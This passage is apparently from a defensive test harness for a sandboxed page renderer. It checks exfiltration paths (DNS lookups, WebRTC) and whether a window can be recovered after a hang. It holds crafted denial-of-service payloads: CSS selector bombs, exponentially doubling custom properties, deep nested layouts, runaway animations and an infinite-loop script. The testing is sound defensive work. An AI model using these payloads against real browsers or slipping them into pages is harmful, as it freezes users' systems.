  if (budget && budget.refused > 0 && budget.elements <= 40_010) pass('more, all together', `${budget.elements} elements built and ${budget.refused} refused, so a page and what it adds share one limit`);
  else fail('more, all together', budget ? `${budget.elements} elements and ${budget.refused} refused` : 'the script never reported adding it');

  const asText = message('css-as-text', 'rendered');
  if (asText && !asText.noStyles && asText.scrollHeight < 3000) pass('stylesheet as text', `nothing of it could be shown, and the page measured ${asText.scrollHeight} tall`);
  else fail('stylesheet as text', asText ? `the page measured ${asText.scrollHeight} tall, with noStyles ${asText.noStyles}` : 'the script never reported drawing it');

  // What the design rests on, stated so a change in a browser shows up here.
  const lookups = name => outside.lookups.filter(found => found.startsWith(`fnleak-${name}-`));
  if (lookups('control').length) {
    pass('control: name lookups', 'lookups can be seen here');
    const seen = [...new Set(lookups('real'))];
    if (seen.length) fail('name lookups from our script', seen.join(', '));
    else pass('name lookups from our script', 'a <link> in a tree caused none');
    const policy = [...new Set(lookups('policy'))];
    note('<link> under the policy, with no allowlist', policy.length ? `caused lookups (${policy.join(', ')}), which is why a page goes over as a tree` : 'caused no lookups here');
  } else note('name lookups', 'could not watch them here, so this says nothing either way');
  note('WebRTC under the policy, in script', outside.udp || outside.tcp ? `${outside.udp} UDP packets and ${outside.tcp} TCP connections reached the chosen address, which is why no script from a model runs here` : 'nothing got out here');

  // The window's guard, with its control.
  report.length = 0;
  outside.http.length = 0;
  await runWindow([{ name: 'window-control', attempt: 'control', base: BASE }], { FRAME_CHECK_NO_GUARD: '1' }, async () => outside.http.length > 0, 20_000);
  if (hits('guardcontrol').length) pass('control: window with no guard', 'it reached the listener, so the guard is what stopped it');
  else fail('control: window with no guard', 'nothing got out with no guard, so the guard result proves nothing');
}

// ---- A page that hangs the window

function hangPages() {
  const nest = (depth, leaf) => { let node = leaf; for (let index = 0; index < depth; index += 1) node = { t: 'div', c: [{ t: 'span', c: ['x'] }, node] }; return node; };
  const many = count => Array.from({ length: count }, () => ({ t: 'i' }));
  const selectors = Array.from({ length: 300 }, (_, index) => `i:nth-child(${index + 2}n):has(~ i:has(~ i:has(~ i:has(~ i:not(:nth-last-child(${index + 3}n))))))`).join(',') + '{color:red}';
  // Each custom property is twice the last, which is a billion copies by the thirtieth.
  const doubling = Array.from({ length: 60 }, (_, index) => `--v${index + 1}:var(--v${index}) var(--v${index});`).join('');
  const orthogonal = 'div{display:inline-grid;grid-template-columns:repeat(2,minmax(min-content,max-content));grid-template-rows:repeat(2,auto);aspect-ratio:1;writing-mode:vertical-rl;width:fit-content;height:100%}div div{writing-mode:horizontal-tb}';
  const repaint = 'i{position:absolute;inset:0;filter:blur(200px) drop-shadow(0 0 400px red);backdrop-filter:blur(200px);mix-blend-mode:difference;animation:s 1ms infinite}@keyframes s{to{transform:rotate(1deg) scale(1.01)}}';
  const relayout = 'i{display:inline-block;animation:w 1ms infinite alternate}@keyframes w{to{width:40px;font-size:40px;margin:9px}}';
  return [
    { name: 'hang-layout', tree: [nest(60, { t: 'span', c: ['x'] })], css: 'div{display:grid;grid-template-columns:minmax(min-content,max-content) minmax(0,1fr)}' },
    { name: 'hang-orthogonal', tree: [nest(60, { t: 'span', c: ['x'] })], css: orthogonal },
    // How deep that one has to go, which says what a limit on depth would and wouldn't do.
    { name: 'hang-orthogonal-32', tree: [nest(32, { t: 'span', c: ['x'] })], css: orthogonal },
    { name: 'hang-orthogonal-24', tree: [nest(24, { t: 'span', c: ['x'] })], css: orthogonal },
    { name: 'hang-orthogonal-16', tree: [nest(16, { t: 'span', c: ['x'] })], css: orthogonal },
    { name: 'hang-orthogonal-12', tree: [nest(12, { t: 'span', c: ['x'] })], css: orthogonal },
    { name: 'hang-selectors', tree: many(8000), css: selectors },
    { name: 'hang-variables', tree: many(100), css: `html{--v0:0;${doubling}}i{width:calc(var(--v60));content:var(--v60)}` },
    { name: 'hang-paint', tree: many(4000), css: repaint },
    { name: 'hang-relayout', tree: many(8000), css: relayout },
    // The same, arriving as more for a page that keeps going, where the freeze watch has to catch it too.
    { name: 'hang-more', tree: [{ t: 'main', c: [{ t: 'section', a: { 'data-continues': 'true' }, c: [{ t: 'i' }] }] }], css: relayout, more: ['many'] },
  ].map(page => ({ ...page, real: true, keep: true, wait: 20000 }));
}

async function runHang() {
  // Not something a page can do, because a page has no script. It shows whether a stuck frame takes the window with it,
  // and whether the window can then be got back, which is what Open without Home depends on.
  scene('hang-script', `parent.postMessage({k:'start',v:1},'*');for(;;){}`, '');
  const pages = [{ name: 'hang-script', keep: true, wait: 20000 }, ...hangPages()];
  for (const page of pages) {
    const size = page.tree ? JSON.stringify(page.tree).length / 3 + page.css.length : 0;
    report.length = 0;
    beats.length = 0;
    process.stdout.write(`\n${page.name}${page.tree ? `: about ${Math.round(size / 1000)} KB as a page${size < PAGE_LIMIT ? '' : ', which is over the limit a page would have'}` : ''}\n`);
    const watching = { done: false };
    const settled = runWindow([page], { FRAME_CHECK_VISIBLE: '1' }, async () => watching.done, 60_000);
    await watchForHang(page);
    watching.done = true;
    await settled;
  }
}

async function watchForHang(page) {
  const started = Date.now();
  while (!beats.length && Date.now() - started < 15_000) await sleep(100);
  if (!beats.length) return fail(page.name, 'the window never started');
  let stalled = false;
  let longest = 0;
  // Keeps watching after the page says it's drawn, because animation only starts then.
  let drawn = null;
  while (Date.now() - started < 30_000) {
    const gap = Date.now() - beats.at(-1).at;
    longest = Math.max(longest, gap);
    if (gap > 5000) { stalled = true; break; }
    if (!drawn && message(page.name, 'rendered')) drawn = Date.now() - started;
    if (drawn && Date.now() - started > drawn + 8000) break;
    await sleep(100);
  }
  if (!stalled) return note(page.name, `the window kept going, with its longest gap ${longest} ms${drawn ? `, and the page reported drawn ${drawn} ms after the window started` : ', and the page never reported drawn'}`);
  note(page.name, 'the window stopped responding for more than 5 seconds');
  for (const how of ['navigate', 'rebuild']) {
    writeFileSync(recoverFile, how);
    const asked = Date.now();
    while (Date.now() - asked < 10_000) {
      if (beats.at(-1).from.includes(`recovered=${how}`)) return pass(page.name, `got the window back from outside it, by ${how}, ${Date.now() - asked} ms after asking`);
      await sleep(100);
    }
    note(page.name, `${how} did not bring it back within 10 seconds`);
  }
  return fail(page.name, 'nothing got the window back from outside it');
}

// ---- Start

let stop = () => {};
try {
  build();
  stop = listen();
  await sleep(300);
  if (args.has('--hang')) await runHang();
  else await runAttacks();
} catch (error) {
  fail('check', error.message);
} finally {
  stop();
  rmSync(scratch, { recursive: true, force: true });
}

const failed = results.filter(result => result.kind === 'FAIL').length;
process.stdout.write(`\n${results.filter(result => result.kind === 'PASS').length} passed, ${failed} failed, ${results.filter(result => result.kind === 'NOTE').length} notes.\n`);
process.exit(failed ? 1 : 0);
